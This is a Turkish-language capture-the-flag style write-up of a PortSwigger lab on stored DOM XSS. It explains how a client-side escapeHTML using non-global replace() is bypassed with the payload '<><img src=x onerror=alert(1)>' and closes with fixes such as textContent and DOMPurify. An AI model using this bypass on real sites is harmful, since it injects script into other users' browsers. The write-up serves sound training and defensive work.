---
title: "Stored DOM XSS"
short_title: "Stored DOM XSS"
slug: stored-dom-xss
order: 16
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-stored"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, dom-xss, stored-xss, owasp-a03]
description: "Yorumlar istemci tarafında hatalı bir HTML kaçışlama fonksiyonuyla işleniyor; replace() fonksiyonunun yalnızca ilk eşleşmeyi değiştirmesi nedeniyle ikinci özel karakter kaçışlanmadan kalıyor."
tldr:
  vuln: "Yorum alanında stored DOM XSS"
  impact: "Blog yazısını görüntüleyen her kullanıcının tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "İstemci tarafındaki HTML kaçışlama fonksiyonu `replace()` kullanıyor; bu yöntem global bayrak olmadan yalnızca ilk eşleşmeyi değiştirir"
  fix: "`replace()` yerine `replaceAll()` veya `/g` bayrağı; tercihen `innerHTML` yerine `textContent`"
---

## Senaryo

Blog uygulamasının yorum özelliği, yorumları bir API üzerinden yüklüyor ve istemci tarafında JavaScript ile sayfaya yazıyor. Hedef, `alert()` fonksiyonunu çağıran bir stored XSS saldırısı gerçekleştirmek.

## Keşif

Blog yazısı yüklendiğinde yorumlar ayrı bir AJAX isteğiyle çekiliyor:

```http
GET /post/comment?postId=1 HTTP/2
Host: <lab-id>.web-security-academy.net
```

Yanıt JSON formatında yorum verilerini içeriyor. Bu veriyi sayfaya yazan JavaScript dosyası `loadCommentsWithVulnerableEscapeHtml.js` olarak yükleniyor — dosya adı bile zafiyete işaret ediyor.

Yorum gönderildiğinde:

```http
POST /post/comment HTTP/2
Content-Type: application/x-www-form-urlencoded

csrf=<token>&postId=1&comment=test&name=attacker&email=a@b.com&website=
```

## Analiz

JavaScript dosyasındaki HTML kaçışlama fonksiyonu incelendiğinde:

```javascript
function escapeHTML(html) {
    return html.replace('<', '&lt;').replace('>', '&gt;');
}
```

Kritik hata: `replace()` fonksiyonu **global bayrak (`/g`) olmadan** kullanılıyor. JavaScript'te `String.replace()` varsayılan olarak yalnızca **ilk eşleşmeyi** değiştirir:

```javascript
'<><img src=x>'.replace('<', '&lt;')
// Sonuç: '&lt;><img src=x>'  — yalnızca ilk < değişti!
```

Bu, ilk `<` ve `>` kaçışlanırken sonraki özel karakterlerin aynen kaldığı anlamına gelir.

## İstismar

İlk `<>` çifti kaçışlama fonksiyonunu "tüketecek", asıl payload kaçışlanmadan kalacak:

```text
Yorum: <><img src=x onerror=alert(1)>
```

Kaçışlama fonksiyonu bu girdiyi şöyle işler:

```javascript
escapeHTML('<><img src=x onerror=alert(1)>')
// Adım 1: '<' → '&lt;'  (yalnızca ilk <)
// Sonuç: '&lt;><img src=x onerror=alert(1)>'
// Adım 2: '>' → '&gt;'  (yalnızca ilk >)
// Sonuç: '&lt;&gt;<img src=x onerror=alert(1)>'
```

İlk `<>` kodlanmış ama `<img src=x onerror=alert(1)>` **olduğu gibi** kalmış. Bu değer `innerHTML` ile DOM'a yazıldığında tarayıcı `<img>` etiketini oluşturur, `src=x` yüklenemez ve `onerror` tetiklenir.

Yorum formunda Comment alanına `<><img src=x onerror=alert(1)>` yazılıp gönderilir. Blog yazısı yeniden yüklendiğinde `alert(1)` çalışır.

> **NOT** Bu zafiyet **hem stored hem DOM XSS** özelliği taşır: girdi sunucuda saklanıyor (stored) ama zafiyet istemci tarafındaki hatalı kaçışlama fonksiyonunda (DOM). Sunucu tarafındaki testler bu zafiyeti kaçırabilir çünkü ham API yanıtında payload kodlanmamış olarak gelmektedir — asıl hata istemci tarafındaki render aşamasındadır.
{: .note }

## Kök neden

`String.replace()` fonksiyonu regex yerine string argüman aldığında yalnızca ilk eşleşmeyi değiştirir. Bu, JavaScript dilinin bilinen bir davranışıdır ama geliştiriciler tarafından sıkça gözden kaçırılır:

```javascript
// Zafiyetli
html.replace('<', '&lt;').replace('>', '&gt;')

// İlk < → &lt;  ama ikinci, üçüncü... < değişmez
```

## Düzeltme

En sağlam çözüm `innerHTML` yerine `textContent` kullanmaktır — `textContent` değeri düz metin olarak yazar, HTML olarak ayrıştırmaz:

```javascript
element.textContent = comment.body;
```

HTML çıktısı gerekliyse kaçışlama fonksiyonu global bayrakla veya `replaceAll()` ile düzeltilmeli:

```javascript
// Düzeltilmiş — global bayrak
function escapeHTML(html) {
    return html.replace(/&/g, '&amp;')
               .replace(/</g, '&lt;')
               .replace(/>/g, '&gt;')
               .replace(/"/g, '&quot;')
               .replace(/'/g, '&#039;');
}
```

Dikkat: `&` karakteri de kodlanmalı ve sıralama önemlidir (`&` ilk kodlanmalı, aksi halde diğer kodlamaların `&` işaretleri tekrar kodlanır).

Ek savunma katmanları:

- DOMPurify gibi güvenilir bir kütüphane ile HTML sanitizasyonu.
- **CSP** satır içi olay işleyicilerini (`onerror`, `onload`) engelleyebilir.

## Çıkarımlar

- Kendi kaçışlama fonksiyonunu yazmak risklidir. `replace()` ile `replaceAll()` arasındaki fark gibi ince hatalar zafiyete yol açar.
- Stored DOM XSS'te sunucu tarafı tarama araçları zafiyeti kaçırabilir çünkü ham veri güvenli görünür; hata istemci tarafındaki render mantığındadır.
- `innerHTML` kullanımı her zaman potansiyel bir XSS yüzeyidir. Kullanıcı verisi gösterilecekse `textContent` tercih edilmeli; HTML gerekiyorsa DOMPurify ile sanitize edilmeli.
